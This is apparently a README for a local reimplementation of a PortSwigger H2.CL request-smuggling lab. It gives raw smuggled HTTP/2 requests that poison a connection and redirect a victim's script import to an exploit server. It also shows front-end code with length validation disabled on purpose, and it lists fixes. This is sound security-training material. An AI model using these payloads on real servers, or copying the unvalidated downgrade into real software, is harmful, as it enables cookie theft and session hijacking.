# Lab: H2.CL request smuggling

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python + real HTTP/2 front-end + Docker)
>
> **Original lab ID format:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** smuggle a fake `Content-Length` mismatch through an HTTP/2 → HTTP/1.1 downgrade so the victim's browser loads a malicious JavaScript file from the exploit server (calling `alert(document.cookie)`).
> **Note:** the intended solution requires HTTP/1.1 techniques; switch protocols in your client.

A hands-on, white-box recreation: our front-end is a **real HTTP/2 server** (hyper-h2) that downgrades requests to HTTP/1.1 — and it copies the `Content-Length` header **verbatim**, never comparing it with the actual DATA frames. That's the H2.CL desync.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Service | URL | What it runs |
|---|---|---|
| `frontend` | HTTP/2 only (h2c, plaintext) on **:3600** | **H2 → H1 downgrade, CL copied verbatim** |
| `backend` | internal (`backend:3001`) | HTTP/1.1 origin with the `/resources` redirect sink |
| `exploit-server` | http://127.0.0.1:8894 | serves `/resources` → `alert(document.cookie)` |

Clients must speak **HTTP/2** (no TLS). Use the tests with `h2`, or set the
protocol to HTTP/2 in your tool. Check the tests for a working client:

```bash
python tests/verify_h2cl.py        # run with Python that has `h2` installed
```

```bash
docker compose logs -f backend     # watch the desync happen
```

---

## 2. The challenge

HTTP/2 has no Content-Length framing; it uses DATA frames. But a `Content-Length`
HEADER can still appear on an HTTP/2 request. Our front-end:

1. receives the H2 request (headers + DATA frames),
2. **downgrades** it to HTTP/1.1: copies every header, including
   `Content-Length: 0`, and appends the DATA frames as the body.

The back-end then sees:

```
POST / HTTP/1.1
Host: …
Content-Length: 0          ← copied verbatim (never reconciled with DATA)

GET /hopefully404 HTTP/1.1 ← the DATA frames become the next request
Foo: x
```

Because `Content-Length: 0`, the back-end considers the request over after the
headers and treats the DATA as the **start of the next request** on the same
keep-alive connection. A normal-looking `Content-Length` — just wrong for the
actual body — is all it takes.

| Server | Frames the request by | Result |
|---|---|---|
| front-end (H2) | DATA frames | request boundary at END_STREAM |
| front-end (H1 downgrade) | copied `Content-Length` header | request boundary at CL |
| back-end (H1) | `Content-Length: 0` | boundary **right after headers** → body is the next request |

---

## 3. Step-by-step solution (mirrors the official one, on local hosts)

### Step 1 — confirm the desync

Send an HTTP/2 `POST /` with `Content-Length: 0` and a DATA stream containing a
complete smuggled request:

```
POST / HTTP/2
Host: academy.lvh.me:3600
Content-Length: 0

GET /hopefully404 HTTP/1.1
Host: academy.lvh.me:3600
Content-Length: 0

```

Then a follow-up request on the **same H2 connection**:

```
GET / HTTP/2
Host: academy.lvh.me:3600
```

Every *second* request on that connection receives the **404 of the smuggled
prefix** — the DATA-framed bytes were executed by the back-end as /hopefully404
instead of being ignored. Desync confirmed.

### Step 2 — find the redirect sink

Observe that the back-end redirects `/resources` → `Location: {scheme}://{Host}/resources/`
using the **Host header**. A smuggled prefix can set that Host to anything.

### Step 3 — smuggle a redirect to the exploit server

```
POST / HTTP/2
Host: academy.lvh.me:3600
Content-Length: 0

GET /resources HTTP/1.1
Host: 127.0.0.1:8894
Content-Length: 0

```

Now request `/resources/js/tracking.js` on the same connection. The response is
the smuggled **302 `Location: http://127.0.0.1:8894/resources/`**. The victim's
browser follows it and loads the exploit's `alert(document.cookie)` as the
JavaScript import.

### Step 4 — stage the payload

The exploit server already serves `/resources` (and
`/resources/js/tracking.js`) with `alert(document.cookie)` as
`text/javascript`, like the lab's "change the file path to /resources".

Timing: the lab's victim accesses the home page every ~10s; the connection must
be poisoned *immediately before* the victim's browser imports the script or it
loads the payload without executing it (repeat the attack a few times).

Raw transcript pattern ([tests/verify_h2cl.py](tests/verify_h2cl.py)):

```text
[1] POST / (H2, CL:0, DATA=complete smuggled /hopefully404) -> 404
    follow-up GET / -> 404   (expect 404 = desync confirmed)
[2] POST / (DATA='GET /resources Host:127.0.0.1:8894') -> 404
    follow-up GET /resources/js/tracking.js -> 302  (redirect to exploit)
[3] exploit server /resources -> 200 alert(document.cookie)
```

---

## 4. White-box: what the vulnerable code actually looks like

Everything is in [`frontend.py`](frontend.py), [`backend.py`](backend.py) and
[`http_io.py`](http_io.py).

**The downgrade copies Content-Length verbatim** (`frontend.py` → `downgrade`):

```python
req = f"{method} {path} HTTP/1.1\r\nHost: {host}\r\n"
for name, value in h1:
    req += f"{name}: {value}\r\n"     # includes "content-length: 0" as-received
return req.encode("latin-1") + b"\r\n" + body   # → DATA frames become the body
```

No length reconciliation: an H2 request declaring `Content-Length: 0` while
`send_data()` carries a smuggled prefix downgrades to an H1 request that
"has no body" with the smuggled bytes appended. The back-end
(`http_io.py` → `read_body`) reads CL bytes → 0 → leaves the bytes buffered →
they become the next request.

> hyper-h2 normally **rejects** a Content-Length that disagrees with the DATA
> frames (RFC 9113). The real lab's front-end does not — the build therefore
> neutralises that check with a comment marking it `VULNERABLE`… see
> `frontend.py` for the exact two-line patch. That's what makes the lab
> faithful to the "ambiguous length" description.

**The redirect sink** (`backend.py` → `GET /resources`):

```python
return http_response(302, {"Location": f"{SCHEME}://{host}/resources/", ...})
```

**Data flow of the attack:**

```
attacker (H2)                          frontend (H2→H1)
   │  POST / :content-length: 0         downgrade() copies CL verbatim,
   │  +DATA("GET /resources Host:…")    appends DATA as H1 body
   ▼
backend (H1)
   │  read CL → 0 bytes → respond 404 (to POST)
   │  buffered smuggled "GET /resources Host:127.0.0.1:8894" = NEXT request
   ▼
   │  302 Location: http://127.0.0.1:8894/resources/
   ▼  (misattributed to the victim's next request on the same connection)
victim: GET /resources/js/tracking.js → 302 → exploit script → alert(document.cookie)
```

The exploit requires three conditions:

```text
Front-end downgrades H2→H1 and copies Content-Length verbatim (no reconciliation)
        +
Back-end frames by Content-Length (ignores the extra bytes = next request)
        +
Old-style HTTP/1.1 connection reuse (keep-alive) carries the desync forward
        =
One ambiguous H2 request poisons the next request on the connection
```

---

## 5. Notes and honesty

- **This is not CL.TE.** Both sides use Content-Length; the mismatch is
  between what the *HTTP/2 DATA frames* contained and what the *downgraded
  Content-Length header* claims. H2.CL is its own desync class.
- **hyper-h2 strictness.** The `h2` library validates Content-Length like a
  well-behaved HTTP/2 stack. The lab's front-end explicitly does not, so the
  local build disables that validation to reproduce the described behaviour —
  this is a faithful "vulnerable front-end", not a hack of the lab.
- **Single shared upstream per H2 connection** keeps the desync deterministic:
  the smuggled bytes are consumed by the follow-up request on the same
  connection, exactly like the lab.

---

## 6. The fixes

| Layer | Vulnerable behaviour | Fix |
|---|---|---|
| Downgrade | copies Content-Length verbatim from H2 headers | recompute length from the actual DATA frames (or drop CL entirely for H2) |
| Front-end validation | doesn't reconcile header length with body length | validate H2 requests per RFC 9113 before forwarding |
| Back-end | trusts Content-Length, leaves stray bytes in the buffer | read or close body per RFC 7230 §3.3.3 |
| Connection reuse | one upstream connection shared by sequential requests | close/rekey connections, or correlate responses to requests |

---

## 7. Learning checklist

- [ ] Explain how `Content-Length: 0` on an HTTP/2 request becomes a body-less H1 request.
- [ ] Explain why the DATA frames are then parsed as the *next* request (CL.0-like at the H1 layer).
- [ ] Reproduce the desync (follow-up gets the smuggled 404).
- [ ] Redirect the follow-up to the exploit server (smuggled Host).
- [ ] Confirm the timing requirement (poison immediately before the victim's import).

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../README.md). Source: PortSwigger Web Security Academy — [H2.CL request smuggling](https://portswigger.net/web-security/request-smuggling/http2/lab-h2-cl-request-smuggling).*